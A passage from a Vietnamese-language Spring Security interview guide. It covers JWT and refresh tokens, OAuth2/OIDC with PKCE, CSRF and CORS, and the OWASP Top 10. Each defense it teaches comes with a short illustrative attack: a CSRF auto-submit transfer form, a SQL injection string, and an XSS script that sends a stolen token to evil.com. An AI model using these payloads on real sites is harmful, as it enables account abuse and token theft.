                .expiresAt(now.plus(Duration.ofMinutes(15)))     // access token ngắn hạn
                .id(UUID.randomUUID().toString())                 // jti – dùng cho blacklist nếu cần
                .claim("roles", auth.getAuthorities().stream()
                        .map(GrantedAuthority::getAuthority)
                        .map(a -> a.replace("ROLE_", ""))
                        .toList())
                .build();
        JwsHeader header = JwsHeader.with(SignatureAlgorithm.RS256).keyId("key-1").build();
        return encoder.encode(JwtEncoderParameters.from(header, claims)).getTokenValue();
    }

    public String createRefreshToken(Authentication auth) {
        // Refresh token nên là chuỗi ngẫu nhiên opaque lưu (dạng hash) trong DB, không nhất thiết là JWT
        byte[] bytes = new byte[32];
        new SecureRandom().nextBytes(bytes);
        return Base64.getUrlEncoder().withoutPadding().encodeToString(bytes);
    }
}
```

Những gì đoạn code làm:
- `JwtConfig` tạo cặp khoá RSA, một `JwtEncoder` để ký bằng private key (gắn `kid = key-1`) và một `JwtDecoder` để verify bằng public key. Decoder tạo từ public key RSA mặc định chỉ chấp nhận RS256 (nhờ vậy chống được algorithm confusion) và tự kiểm tra `exp`/`nbf`.
- `createAccessToken` tạo access token sống 15 phút, có đủ `iss`, `sub`, `aud`, `iat`, `exp`, `jti`, và claim `roles` (đã bỏ tiền tố `ROLE_`, khớp với converter ở Phần 4.3).
- `createRefreshToken` tạo **chuỗi ngẫu nhiên 32 byte** chứ không phải JWT. Refresh token cần được lưu và thu hồi được ở server, nên một chuỗi "mờ" (opaque) lưu dạng hash trong DB là đủ và an toàn hơn.

> ⚠️ Trong thực tế, nên dùng một **Authorization Server chuẩn** (Keycloak, Auth0, Okta, Azure AD/Entra ID, Spring Authorization Server) thay vì tự viết phần phát hành token. Tự làm rất dễ sai ở những chi tiết bảo mật nhỏ.

### 7.5. Access token & refresh token

Access token cần **ngắn hạn** (vì khó thu hồi), nhưng bắt người dùng đăng nhập lại mỗi 15 phút thì không chấp nhận được. Giải pháp là dùng **hai loại token**:

```
Client                         Auth API                          Resource API
  │── login (user/pass) ────────►│
  │◄── access(15') + refresh(7d)─│
  │── GET /orders  Bearer access ──────────────────────────────────►│ verify chữ ký, exp, aud
  │◄────────────────────────────────────────────────────────── 200 ─│
  │    ... access hết hạn ...
  │── GET /orders  Bearer access ──────────────────────────────────►│
  │◄──────────────────────────────────────────────────────────── 401│
  │── POST /refresh (refresh token) ─►│ kiểm tra trong DB: tồn tại, chưa dùng, chưa revoke
  │◄── access mới + refresh MỚI ──────│ (rotation: vô hiệu refresh cũ)
```

Đọc sơ đồ:
1. Đăng nhập xong, client nhận access token sống 15 phút và refresh token sống 7 ngày.
2. Client gọi API bằng access token. API verify cục bộ, không hỏi ai.
3. Sau 15 phút access token hết hạn, API trả 401.
4. Client gửi refresh token tới endpoint `/refresh` của auth API. Auth API **tra DB**: refresh token có tồn tại không, đã dùng chưa, đã bị thu hồi chưa.
5. Nếu hợp lệ, client nhận access token mới **và refresh token mới**; refresh token cũ bị vô hiệu.

Đặc điểm của hai loại:
- **Access token**: ngắn hạn (5–15 phút), stateless, verify cục bộ, gửi tới mọi API.
- **Refresh token**: dài hạn, **stateful** (lưu trong DB hoặc Redis ở dạng hash), **chỉ gửi tới auth endpoint**, không bao giờ gửi tới API nghiệp vụ.

**Refresh token rotation kèm reuse detection:**
- Mỗi lần refresh, server cấp refresh token mới và đánh dấu cái cũ "đã dùng".
- Nếu một refresh token **đã dùng** lại được gửi lên lần nữa, đó là dấu hiệu nó đã bị đánh cắp: hoặc kẻ trộm đang dùng nó, hoặc người dùng thật đang dùng nó sau khi kẻ trộm đã dùng trước. Server không biết ai là ai, nên **thu hồi cả "họ" token** (family, tức mọi token sinh ra từ cùng một lần đăng nhập), buộc đăng nhập lại.

### 7.6. Revoke JWT

Vì JWT stateless, server không có danh sách token để xoá. Một token đã phát sẽ hợp lệ tới khi hết hạn. Các cách xử lý, từ phổ biến tới đặc biệt:

1. **Access token ngắn hạn kết hợp thu hồi refresh token.** Đây là cách phổ biến nhất: khi logout hay khoá tài khoản, thu hồi refresh token trong DB; access token hiện tại sẽ tự hết hạn sau vài phút.
2. **Blacklist theo `jti`** trong Redis, với TTL bằng thời gian còn lại của token. Mỗi request phải tra Redis, nên mất một phần tính stateless.
3. **Token version theo user**: lưu `tokenVersion` trong DB, nhúng vào token. Khi user đổi mật khẩu hay "đăng xuất khỏi mọi thiết bị", tăng version; token mang version cũ bị từ chối. Cũng cần tra cứu (có thể cache).
4. **Token introspection** (RFC 7662) với opaque token: resource server hỏi auth server mỗi lần xem token còn hợp lệ không (có thể cache ngắn hạn).
5. **Đổi signing key**: vô hiệu **toàn bộ** token đã phát. Biện pháp khẩn cấp khi lộ khoá.

Mọi cách ngoài cách 1 đều đánh đổi một phần lợi ích "không cần tra cứu" của JWT.

### 7.7. Lưu token ở đâu (phía trình duyệt)

| Nơi lưu | XSS | CSRF | Ghi chú |
|---|---|---|---|
| `localStorage` / `sessionStorage` | **Bị đánh cắp** nếu có XSS | Không bị | Đơn giản, phổ biến nhưng rủi ro |
| Memory (biến JS) | Khó lấy hơn (vẫn bị lạm dụng trong phiên nếu có XSS) | Không bị | Mất khi reload trang, nên kết hợp refresh token trong cookie |
| Cookie `HttpOnly; Secure; SameSite=Strict/Lax` | JS không đọc được | Có nguy cơ, cần SameSite và CSRF token | Khuyến nghị cho refresh token và mô hình BFF |

Giải thích các thuộc tính cookie: **`HttpOnly`** khiến JavaScript không đọc được cookie; **`Secure`** chỉ gửi cookie qua HTTPS; **`SameSite`** hạn chế trình duyệt gửi cookie trong request xuất phát từ trang web khác (`Strict` chặn hoàn toàn, `Lax` cho phép khi người dùng bấm link điều hướng thông thường).

Với mobile app, dùng secure storage của hệ điều hành: Keychain (iOS), Keystore (Android).

**Câu trả lời senior**: không có nơi lưu nào "an toàn tuyệt đối". **XSS là gốc rễ**: nếu kẻ tấn công chạy được JavaScript trên trang của bạn, họ có thể thao tác thay người dùng dù không lấy được token. Vì vậy phòng XSS (CSP, escape output) quan trọng hơn việc chọn chỗ lưu. Kiến trúc an toàn nhất cho SPA hiện nay là BFF với session cookie HttpOnly.

**Khi phỏng vấn, trả lời gọn như sau:** *"JWT gồm header, payload, signature, mã hoá base64url; nó chỉ được ký chứ không mã hoá, nên không đặt dữ liệu nhạy cảm. Khi verify phải kiểm tra chữ ký, `exp`, `iss`, `aud` và cố định thuật toán để chống `alg: none` và algorithm confusion. Với microservices tôi dùng RS256 hoặc ES256: auth server giữ private key, các service lấy public key qua JWKS, đổi khoá bằng `kid`. Access token ngắn hạn, refresh token dài hạn lưu dạng hash ở server, có rotation và phát hiện dùng lại. Thu hồi chủ yếu dựa vào access token ngắn và thu hồi refresh token, thêm blacklist `jti` khi cần."*

---

## Phần 8: OAuth2 & OpenID Connect

### 8.1. Bài toán: cho ứng dụng khác truy cập dữ liệu mà không đưa mật khẩu

Một app in ảnh muốn lấy ảnh từ Google Photos của bạn. Cách tệ nhất: bạn đưa mật khẩu Google cho app in ảnh. App đó có toàn quyền tài khoản của bạn, bạn không thu hồi được nếu không đổi mật khẩu, và nếu app bị hack thì mật khẩu Google của bạn bị lộ.

**OAuth2** giải quyết bằng **uỷ quyền**: bạn đăng nhập **trực tiếp với Google**, đồng ý cho app in ảnh "chỉ được đọc ảnh", và Google cấp cho app một **access token** giới hạn đúng quyền đó. App không bao giờ thấy mật khẩu của bạn, và bạn có thể thu hồi quyền bất cứ lúc nào.

> 💡 **Hình dung đời thường**: OAuth2 giống **thẻ phòng khách sạn**. Lễ tân (authorization server) kiểm tra CMND của bạn rồi phát thẻ chỉ mở được phòng 305 và phòng gym, có hạn đến trưa mai. Bạn đưa thẻ cho người dọn phòng thì người đó chỉ vào được đúng những chỗ đó. Không ai cần biết số CMND của bạn để mở cửa.

### 8.2. Các vai trò

| Vai trò | Giải thích | Ví dụ |
|---|---|---|
| **Resource Owner** | Chủ sở hữu dữ liệu | Người dùng |
| **Client** | Ứng dụng muốn truy cập dữ liệu thay mặt người dùng | SPA, mobile app, backend web app, service khác |
| **Authorization Server** | Nơi xác thực người dùng và phát token | Keycloak, Auth0, Okta, Entra ID, Spring Authorization Server |
| **Resource Server** | API giữ dữ liệu, chấp nhận access token | API của bạn (Spring Boot với `oauth2ResourceServer`) |

### 8.3. OAuth2 vs OpenID Connect

Đây là điểm hay bị nhầm. **OAuth2 là framework uỷ quyền (authorization)**: nó cấp access token để truy cập tài nguyên, nhưng **không định nghĩa** cách biết người dùng là ai. Access token có thể là một chuỗi mờ, client không có cách chuẩn nào để đọc ra "đây là ai".

**OpenID Connect (OIDC)** là **lớp xác thực (authentication)** xây trên OAuth2. Nó thêm:
- **ID token**: một JWT chứa thông tin người dùng (ai, đăng nhập lúc nào), với `aud` là **client**. Client đọc nó để biết ai vừa đăng nhập.
- Scope **`openid`** để yêu cầu OIDC.
- Endpoint **UserInfo** để lấy thêm thông tin người dùng.
- **Discovery** ở `/.well-known/openid-configuration`: một tài liệu JSON liệt kê mọi endpoint (authorize, token, jwks_uri...), nhờ đó client và resource server chỉ cần biết địa chỉ issuer là tự cấu hình được.

Khi bạn bấm "Đăng nhập bằng Google", đó là OIDC.

| | Access token | ID token |
|---|---|---|
| Dành cho | Resource server (API) | Client (để biết ai đã đăng nhập) |
| Định dạng | JWT hoặc chuỗi mờ (opaque) | Luôn là JWT |
| Có gửi tới API không? | Có | **Không** nên |

Vì sao không gửi ID token tới API? ID token có `aud` là client, không phải API. Nó được thiết kế để client đọc, không mang scope để phân quyền truy cập API. Dùng nó gọi API là dùng sai mục đích và bỏ qua việc kiểm tra `aud`.

### 8.4. Authorization Code + PKCE

Đây là flow quan trọng nhất, dùng khi có người dùng đăng nhập qua trình duyệt.

```
 User/Browser          Client (SPA/mobile/web)              Authorization Server          Resource Server
     │                        │ tạo code_verifier (ngẫu nhiên)        │                            │
     │                        │ code_challenge = BASE64URL(SHA256(verifier))                       │
     │◄── redirect ───────────│                                        │                            │
     │── GET /authorize?response_type=code&client_id&redirect_uri&scope=openid orders.read         │
     │      &state=xyz&code_challenge=...&code_challenge_method=S256 ─►│                            │
     │◄────────────── trang login + consent ───────────────────────────│                            │
     │── đăng nhập ───────────────────────────────────────────────────►│                            │
     │◄── 302 redirect_uri?code=abc&state=xyz ─────────────────────────│                            │
     │── code ───────────────►│ kiểm tra state                         │                            │
     │                        │── POST /token (code, code_verifier, client_id[, secret]) ──►│       │
     │                        │◄── access_token, id_token, refresh_token ───────────────────│       │
     │                        │── GET /orders  Authorization: Bearer access_token ──────────────────►│
```

Đi từng bước:
1. Client sinh một chuỗi ngẫu nhiên bí mật gọi là **`code_verifier`**, và tính **`code_challenge`** = BASE64URL(SHA256(verifier)). Client giữ verifier cho riêng mình.
2. Client chuyển hướng trình duyệt tới `/authorize` của authorization server, kèm `client_id`, `redirect_uri`, `scope`, một giá trị `state` ngẫu nhiên, và `code_challenge`.
3. Authorization server hiển thị trang đăng nhập và trang đồng ý cấp quyền. **Người dùng nhập mật khẩu tại authorization server**, không phải tại client.
4. Đăng nhập xong, authorization server chuyển hướng về `redirect_uri` kèm một **authorization code** (`code=abc`) và `state` ban đầu.
5. Client kiểm tra `state` khớp với giá trị đã gửi.
6. Client gọi `/token` qua kênh trực tiếp server-tới-server (back-channel), gửi `code` cùng **`code_verifier`**.
7. Authorization server tính SHA256 của verifier, so với challenge đã nhận ở bước 2. Khớp thì trả về access token, ID token, refresh token.
8. Client dùng access token gọi API.

Vì sao phải qua bước trung gian "code" thay vì trả token luôn? Vì **code đi qua trình duyệt** (URL redirect), nơi có thể bị lộ qua lịch sử, log, extension. Code chỉ dùng **một lần** và sống rất ngắn. **Token thì được đổi qua back-channel**, không đi qua trình duyệt.

**PKCE (Proof Key for Code Exchange, RFC 7636)** để làm gì? Giả sử kẻ tấn công chặn được authorization code (ví dụ trên mobile, một app độc hại đăng ký cùng URL scheme). Không có PKCE, kẻ đó đổi code lấy token được. Có PKCE, kẻ đó không có `code_verifier` (chỉ client thật mới có, và nó chưa từng đi qua mạng trước bước 6), nên không đổi được.

> 💡 **Hình dung đời thường**: PKCE giống **gửi đồ ở quầy giữ đồ và xé đôi tờ phiếu**: bạn giữ một nửa (verifier), quầy giữ nửa kia (challenge). Ai nhặt được số thứ tự (code) mà không có nửa phiếu của bạn thì cũng không lấy được đồ.

Ban đầu PKCE dành cho **public client** (SPA, mobile, những client không giữ được secret vì code chạy trên máy người dùng). Hiện nay nó được **khuyến nghị cho mọi client** (theo OAuth 2.0 Security Best Current Practice, đã được xuất bản thành RFC 9700, và bản nháp OAuth 2.1).

Các tham số bảo vệ khác:
- **`state`**: giá trị ngẫu nhiên chống CSRF trên bước redirect (kẻ tấn công không thể lừa client nhận một code của tài khoản khác).
- **`nonce`** (OIDC): giá trị ngẫu nhiên được nhúng vào ID token, chống replay ID token.
- **`redirect_uri`** phải **khớp chính xác** với giá trị đã đăng ký, nếu không kẻ tấn công có thể chuyển code về địa chỉ của họ.

### 8.5. Client Credentials

Khi không có người dùng, ví dụ service A (job đối soát) cần gọi service B (API thanh toán), dùng flow **Client Credentials**:

```
Service A ── POST /token (grant_type=client_credentials, client_id, client_secret, scope) ──► Auth Server
Service A ◄── access_token ──
Service A ── Bearer access_token ──► Service B (resource server)
```

- Dùng cho giao tiếp máy-với-máy, không có người dùng.
- Không có refresh token: hết hạn thì lấy token mới bằng chính client credentials.
- Trong Spring: dùng `spring-boot-starter-oauth2-client` với `OAuth2AuthorizedClientManager`, tích hợp với `RestClient`/`WebClient` để tự lấy token, cache, và lấy lại khi hết hạn.

### 8.6. Các flow bị loại bỏ

- **Implicit flow**: authorization server trả **access token thẳng qua URL fragment** (phần sau dấu `#`) của trình duyệt, không qua bước code. Token bị lộ trong lịch sử trình duyệt, header Referer, và không có cách gắn với client. Flow này bị loại khỏi OAuth 2.1, thay bằng Authorization Code + PKCE.
- **Resource Owner Password Credentials**: client nhận **trực tiếp mật khẩu** của người dùng rồi gửi tới authorization server. Điều này phá vỡ mục đích uỷ quyền (client thấy mật khẩu), và không hỗ trợ MFA hay SSO. Cũng bị loại khỏi OAuth 2.1.
- Thêm một flow nên biết: **Device Authorization Grant** (RFC 8628), dùng cho TV, CLI, thiết bị không có trình duyệt tiện dụng: thiết bị hiển thị một mã ngắn, người dùng mở điện thoại nhập mã để xác nhận.

### 8.7. Spring Boot làm resource server với Keycloak

```xml
<dependency>
  <groupId>org.springframework.boot</groupId>
  <artifactId>spring-boot-starter-oauth2-resource-server</artifactId>
</dependency>
```

```yaml
spring:
  security:
    oauth2:
      resourceserver:
        jwt:
          issuer-uri: http://localhost:8080/realms/shop   # Keycloak realm
          # hoặc jwk-set-uri: http://localhost:8080/realms/shop/protocol/openid-connect/certs
          audiences: orders-api                           # Spring Boot 3.x hỗ trợ property kiểm tra aud
```

Cơ chế:
1. Với `issuer-uri`, Spring gọi discovery endpoint của issuer (lúc khởi động hoặc lần đầu cần) để lấy `jwks_uri`, và kiểm tra claim `iss` của mọi token phải khớp.
2. Bộ public key (JWKS) được cache. Khi gặp token có `kid` lạ, Spring tải lại JWKS. Nhờ vậy hỗ trợ việc authorization server đổi khoá mà không cần restart.
3. `audiences` khiến Spring từ chối token có `aud` không chứa `orders-api`.

**Map role của Keycloak**: Keycloak đặt role trong claim lồng nhau `realm_access.roles` (role cấp realm) và `resource_access.<client>.roles` (role cấp client). Spring mặc định không đọc các claim này, nên cần converter tuỳ chỉnh:

```java
@Bean
JwtAuthenticationConverter keycloakConverter() {
    JwtAuthenticationConverter converter = new JwtAuthenticationConverter();
    converter.setJwtGrantedAuthoritiesConverter(jwt -> {
        Map<String, Object> realmAccess = jwt.getClaimAsMap("realm_access");
        if (realmAccess == null || !(realmAccess.get("roles") instanceof Collection<?> roles)) {
            return List.of();
        }
        return roles.stream()
                .map(r -> (GrantedAuthority) new SimpleGrantedAuthority("ROLE_" + r))
                .toList();
    });
    return converter;
}
```

Converter đọc `realm_access.roles`, ví dụ `["ADMIN", "USER"]`, và biến thành `ROLE_ADMIN`, `ROLE_USER` để dùng với `hasRole(...)`.

Một vài lưu ý thêm:
- Adapter riêng của Keycloak cho Spring (`keycloak-spring-boot-starter`) đã **deprecated**. Hãy dùng hỗ trợ OAuth2/OIDC chuẩn của Spring Security như trên.
- Web app render phía server muốn đăng nhập bằng OIDC: dùng `spring-boot-starter-oauth2-client` với `.oauth2Login()`.
- Muốn tự dựng authorization server: dùng **Spring Authorization Server** (dự án chính thức, thay cho `spring-security-oauth2` cũ đã hết hỗ trợ).

**Khi phỏng vấn, trả lời gọn như sau:** *"OAuth2 là framework uỷ quyền, cấp access token để client truy cập API thay người dùng mà không cần mật khẩu; OpenID Connect là lớp xác thực phía trên, thêm ID token cho client biết ai đăng nhập, cùng UserInfo và discovery. Access token gửi tới API, ID token thì không. Với người dùng qua trình duyệt hay mobile, tôi dùng Authorization Code kèm PKCE: code đi qua trình duyệt nhưng chỉ đổi được token khi có `code_verifier`, cộng `state` chống CSRF. Service với service dùng Client Credentials. Implicit và Password flow bị loại vì lộ token và lộ mật khẩu. Spring Boot làm resource server chỉ cần `issuer-uri`, tự lấy JWKS và hỗ trợ đổi khoá theo `kid`."*

---

## Phần 9: CSRF & CORS

> CSRF và CORS có tên na ná và đều liên quan tới "cross-site", nên rất hay bị nhầm. Tóm tắt trước một câu: **CSRF là một kiểu tấn công** cần phòng chống; **CORS là một cơ chế của trình duyệt** cho phép nới lỏng giới hạn cross-origin.

### 9.1. CSRF (Cross-Site Request Forgery)

#### Bài toán: trình duyệt tự gửi cookie

Bạn đang đăng nhập `bank.com`, trình duyệt giữ cookie session của bank. Bạn mở một tab khác vào `evil.com`, trang này chứa:

```html
<!-- trên evil.com -->
<form action="https://bank.com/transfer" method="POST">
  <input type="hidden" name="to" value="attacker"><input type="hidden" name="amount" value="1000">
</form>
<script>document.forms[0].submit()</script>
```

Điều gì xảy ra, từng bước:
1. Trang `evil.com` tự động submit một form POST tới `bank.com/transfer`.
2. Trình duyệt gửi request tới `bank.com` và **tự động đính kèm cookie của `bank.com`**, vì đó là hành vi mặc định của cookie: gửi kèm mọi request tới domain của nó, bất kể request xuất phát từ trang nào.
3. Server `bank.com` thấy cookie session hợp lệ, tưởng chính bạn yêu cầu chuyển tiền, và thực hiện.

Kẻ tấn công không cần đọc được cookie, chỉ cần **lừa trình duyệt gửi request**. Đó là **CSRF** (giả mạo request từ trang khác).

> 💡 **Hình dung đời thường**: CSRF giống việc kẻ gian **gửi một tờ lệnh chuyển tiền giả** vào hộp thư công ty bạn, đặt đúng chỗ thư ký vẫn lấy giấy tờ để trình ký. Giám đốc (trình duyệt) quen tay đóng dấu (cookie) lên mọi thứ thư ký đưa. Cách chống: mọi lệnh hợp lệ phải kèm một **mã số bí mật** chỉ nội bộ biết.

#### Cách phòng chống

1. **Synchronizer token (CSRF token)**: server sinh một token ngẫu nhiên, gắn với session, và nhúng vào form hoặc đưa cho SPA. Mỗi request thay đổi trạng thái phải gửi lại token này (qua field ẩn hoặc header). Trang `evil.com` **không đọc được** token, vì Same-Origin Policy không cho JavaScript của một trang đọc nội dung của trang khác. Request giả thiếu token sẽ bị từ chối. **Spring Security bật CSRF mặc định.**
2. **Cookie `SameSite=Lax` hoặc `Strict`**: trình duyệt không gửi cookie trong các request xuất phát từ trang khác (với `Lax`, vẫn gửi khi người dùng bấm link điều hướng GET thông thường). Các trình duyệt hiện đại mặc định coi cookie là `Lax` nếu không khai báo (Chrome áp dụng từ 2020).
3. **Kiểm tra header `Origin`/`Referer`**: request từ `evil.com` mang `Origin: https://evil.com`.
4. **GET không bao giờ được thay đổi trạng thái**: vì GET thường được cho phép đi kèm cookie trong nhiều tình huống hơn.

#### Khi nào tắt CSRF được?

**Khi API không dùng cookie để xác thực**, tức token nằm trong header `Authorization: Bearer ...`. Trình duyệt **không tự đính kèm** header này, nên form trên `evil.com` gửi đi sẽ không có token, và request bị từ chối vì chưa xác thực. CSRF không còn khả thi, nên tắt được.

> ⚠️ Nếu bạn lưu JWT trong **cookie** (để tránh XSS), trình duyệt lại tự gửi nó, nên **vẫn phải bật CSRF** (hoặc tối thiểu dùng `SameSite=Strict` kết hợp kiểm tra `Origin`). "Dùng JWT thì tắt CSRF" chỉ đúng khi JWT nằm ở header.

#### SPA với session cookie

```java
http.csrf(csrf -> csrf
        .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse()) // cookie XSRF-TOKEN cho JS đọc
        .csrfTokenRequestHandler(new SpaCsrfTokenRequestHandler()));         // handler tự viết theo docs Spring Security 6
```

Spring ghi CSRF token vào cookie `XSRF-TOKEN` **không** HttpOnly (để JavaScript của SPA đọc được), SPA đọc cookie đó và gửi lại trong header `X-XSRF-TOKEN`. `evil.com` không đọc được cookie của domain khác nên không giả mạo được.

> ⚠️ Spring Security 6 mặc định dùng `XorCsrfTokenRequestAttributeHandler` (mỗi lần trả token, nó được "trộn" với giá trị ngẫu nhiên để chống tấn công BREACH) và **trì hoãn** việc nạp token. Hệ quả: SPA (Angular, React với axios) gửi token thô đọc từ cookie sẽ bị **403** nếu không cấu hình handler phù hợp. Tài liệu Spring Security có mục "Single-Page Applications" hướng dẫn cụ thể (lưu ý: `CsrfConfigurer` của Spring Security 6.5.x, bản đi kèm Boot 3.5, **không** có phương thức `csrf.spa()`; nếu thấy cấu hình rút gọn này trên mạng thì đó là của bản mới hơn, hãy kiểm tra tài liệu đúng phiên bản bạn dùng).

### 9.2. CORS (Cross-Origin Resource Sharing)

#### Bài toán: SPA ở domain này gọi API ở domain khác

SPA chạy ở `https://app.example.com`, API ở `https://api.example.com`. Gọi `fetch("https://api.example.com/orders")` thì trình duyệt báo lỗi CORS. Vì sao?

Trình duyệt áp dụng **Same-Origin Policy (SOP)**: JavaScript của một **origin** (bộ ba scheme + domain + port) **không được đọc response** từ một origin khác, trừ khi server của origin kia cho phép. Đây là hàng rào bảo vệ người dùng: nếu không có nó, JavaScript trên `evil.com` có thể gọi `bank.com` (kèm cookie) và đọc số dư của bạn.

**CORS** là cơ chế để server **nói với trình duyệt** "tôi cho phép origin X đọc response của tôi", thông qua các header `Access-Control-Allow-*`.

Hai điều quan trọng:
- **CORS không phải cơ chế bảo vệ server.** Nó là cách **nới lỏng** SOP. Server vẫn nhận và xử lý request; chỉ là trình duyệt không cho JavaScript đọc kết quả. curl hay Postman hoàn toàn không bị CORS ảnh hưởng.
- **CORS khác CSRF**: CORS kiểm soát việc **đọc response**; CSRF lợi dụng việc **gửi request**. Cấu hình CORS chặt không thay thế được việc chống CSRF.

#### Preflight

Với request "không đơn giản" (method PUT/DELETE, có header `Authorization`, hay `Content-Type: application/json`), trình duyệt **gửi trước một request `OPTIONS`** gọi là **preflight** để hỏi server: "origin này có được gửi request kiểu này không?". Server trả về các header `Access-Control-Allow-Origin`, `-Methods`, `-Headers`. Nếu được phép, trình duyệt mới gửi request thật.

```
Browser (app.example.com)                      API (api.example.com)
   │── OPTIONS /orders                             │
   │   Origin: https://app.example.com             │
   │   Access-Control-Request-Method: POST         │
   │   Access-Control-Request-Headers: authorization│
   │◄── 200  Access-Control-Allow-Origin: https://app.example.com
   │         Access-Control-Allow-Methods: POST ...│
   │── POST /orders  Authorization: Bearer ...  ──►│   (request thật)
```

#### Vì sao `@CrossOrigin` vẫn lỗi khi có Spring Security?

Đây là câu hỏi rất hay gặp. Từng bước:
1. **Preflight `OPTIONS` không mang token** (trình duyệt không gửi credentials trong preflight).
2. Request `OPTIONS` đi vào chain của Spring Security **trước khi** tới Spring MVC.
3. `AuthorizationFilter` thấy request chưa xác thực, trả **401**.
4. Response 401 không có header CORS, nên trình duyệt báo "lỗi CORS", dù cấu hình `@CrossOrigin` trên controller hoàn toàn đúng: request chưa bao giờ tới được controller.

Cách sửa: bật `.cors(...)` trong Spring Security, để `CorsFilter` chạy **trong chain, trước các filter xác thực**, và trả lời preflight ngay.

```java
@Bean
CorsConfigurationSource corsConfigurationSource() {
    CorsConfiguration config = new CorsConfiguration();
    config.setAllowedOrigins(List.of("https://app.example.com")); // KHÔNG dùng "*" khi allowCredentials = true
    config.setAllowedMethods(List.of("GET", "POST", "PUT", "DELETE", "OPTIONS"));
    config.setAllowedHeaders(List.of("Authorization", "Content-Type"));
    config.setAllowCredentials(true);   // cho phép gửi cookie
    config.setMaxAge(3600L);            // cache preflight 1 giờ
    UrlBasedCorsConfigurationSource source = new UrlBasedCorsConfigurationSource();
    source.registerCorsConfiguration("/api/**", config);
    return source;
}
```

`http.cors(Customizer.withDefaults())` (như ở Phần 4.3) sẽ tự dùng bean `CorsConfigurationSource` này. `setMaxAge(3600)` cho phép trình duyệt cache kết quả preflight 1 giờ, giảm số request `OPTIONS`.

> ⚠️ Trình duyệt từ chối tổ hợp `Access-Control-Allow-Origin: *` cùng `Access-Control-Allow-Credentials: true`, và Spring cũng báo lỗi khi bạn cấu hình như vậy. Nếu cần wildcard có kiểm soát (ví dụ mọi subdomain), dùng `allowedOriginPatterns`. Đặc biệt **đừng "phản chiếu" mọi Origin** gửi tới (đọc header `Origin` rồi trả lại y nguyên): làm vậy tương đương mở toang cho mọi trang web, kể cả `evil.com`, đọc dữ liệu kèm cookie của người dùng.

**Khi phỏng vấn, trả lời gọn như sau:** *"CSRF là tấn công lợi dụng việc trình duyệt tự gửi cookie khi một trang khác gửi request tới site của ta; phòng bằng CSRF token, SameSite cookie và kiểm tra Origin. API xác thực bằng Bearer token trong header thì tắt CSRF được, nhưng nếu token nằm trong cookie thì vẫn phải bật. CORS là cơ chế trình duyệt nới lỏng Same-Origin Policy, không phải cơ chế bảo vệ server. Preflight `OPTIONS` không mang token nên nếu chỉ cấu hình `@CrossOrigin` thì Spring Security sẽ chặn nó với 401; phải bật `http.cors()` để `CorsFilter` chạy trước filter xác thực, và không dùng `*` cùng credentials."*

---

## Phần 10: OWASP Top 10 & các lỗ hổng phổ biến

### 10.1. OWASP Top 10 (bản 2021)

**OWASP** (Open Worldwide Application Security Project) là tổ chức phi lợi nhuận về bảo mật ứng dụng. Danh sách **OWASP Top 10** tổng hợp mười nhóm lỗ hổng web phổ biến và nguy hiểm nhất. Interviewer senior thường hỏi bạn kể vài mục và cách phòng trong Spring.

| Mã | Tên | Ví dụ trong Spring và cách phòng |
|---|---|---|
| A01 | Broken Access Control (phân quyền hỏng) | IDOR: `/orders/123` không kiểm tra chủ sở hữu; thiếu `anyRequest().authenticated()`. Phòng: method security, kiểm tra ownership, deny by default |
| A02 | Cryptographic Failures (lỗi mật mã) | Lưu mật khẩu bằng MD5, dùng HTTP không TLS, secret nằm trong git. Phòng: BCrypt/Argon2, TLS, Vault/KMS |
| A03 | Injection | SQL/JPQL nối chuỗi, LDAP injection, OS command injection. Phòng: bind parameter, validate input |
| A04 | Insecure Design (thiết kế không an toàn) | Không giới hạn số lần đăng nhập, logic reset mật khẩu yếu. Phòng: threat modeling từ lúc thiết kế |
| A05 | Security Misconfiguration (cấu hình sai) | Actuator `/env`, `/heapdump` để public; stack trace lộ ra client; CORS `*`. Phòng: chỉ expose `health`, bảo vệ actuator |
| A06 | Vulnerable and Outdated Components (thư viện có lỗ hổng) | Log4Shell (CVE-2021-44228), Spring4Shell (CVE-2022-22965). Phòng: OWASP Dependency-Check, Dependabot, Snyk |
| A07 | Identification and Authentication Failures (lỗi xác thực) | Không chống brute force, session không hết hạn, JWT không kiểm tra `exp` |
| A08 | Software and Data Integrity Failures (lỗi toàn vẹn) | Deserialization dữ liệu không tin cậy (Java serialization, Jackson default typing), pipeline CI/CD bị chèn mã |
| A09 | Security Logging and Monitoring Failures (thiếu log, giám sát) | Không log đăng nhập thất bại; ngược lại, log cả mật khẩu hay token |
| A10 | Server-Side Request Forgery (SSRF) | Server tải URL do người dùng cung cấp và bị lừa truy cập `169.254.169.254` (metadata của cloud). Phòng: whitelist domain, chặn IP nội bộ |

OWASP đã công bố bản cập nhật 2025 với một số thay đổi về thứ tự và hạng mục. Khi phỏng vấn, nắm vững bản 2021 và biết rằng có bản mới hơn là đủ; kiểm tra owasp.org để có danh sách chính xác.

### 10.2. SQL injection

**Bài toán**: ứng dụng ghép đầu vào của người dùng thẳng vào câu truy vấn.

```java
// ❌ SAI: nối chuỗi
String jpql = "select u from User u where u.name = '" + name + "'";   // name = "' or '1'='1"
em.createQuery(jpql);

// ✅ ĐÚNG: bind parameter
em.createQuery("select u from User u where u.name = :name", User.class)
  .setParameter("name", name)
  .getResultList();

// ❌ ORDER BY động không bind được → phải whitelist
private static final Set<String> SORTABLE = Set.of("name", "createdAt");
String sortField = SORTABLE.contains(input) ? input : "createdAt";
```

Với `name = "' or '1'='1"`, câu đầu trở thành `... where u.name = '' or '1'='1'`, điều kiện luôn đúng, trả về **mọi user**. Kẻ tấn công đã thay đổi **cấu trúc** câu truy vấn.

Với **bind parameter**, câu truy vấn được gửi tới DB với chỗ trống `:name`, còn giá trị được gửi riêng. DB luôn coi giá trị là **dữ liệu**, không bao giờ là một phần của câu lệnh, nên chuỗi `' or '1'='1` chỉ là một cái tên kỳ lạ không khớp ai.

Riêng tên cột trong `ORDER BY` **không bind được** (tham số chỉ thay được giá trị, không thay được tên cột), nên phải **whitelist**: chỉ chấp nhận những tên cột đã biết trước.

> ⚠️ JPA hay Spring Data **không tự động miễn nhiễm**: native query hoặc JPQL ghép chuỗi vẫn bị injection như thường.

### 10.3. XSS (Cross-Site Scripting)

**XSS** là khi kẻ tấn công chèn được mã JavaScript chạy trong trình duyệt của người dùng khác. Ví dụ: một bình luận có nội dung `<script>fetch('https://evil.com/?t='+localStorage.token)</script>`. Nếu trang hiển thị bình luận mà không escape, script chạy trong trình duyệt của mọi người đọc, gửi token của họ về cho kẻ tấn công.

Ba dạng:
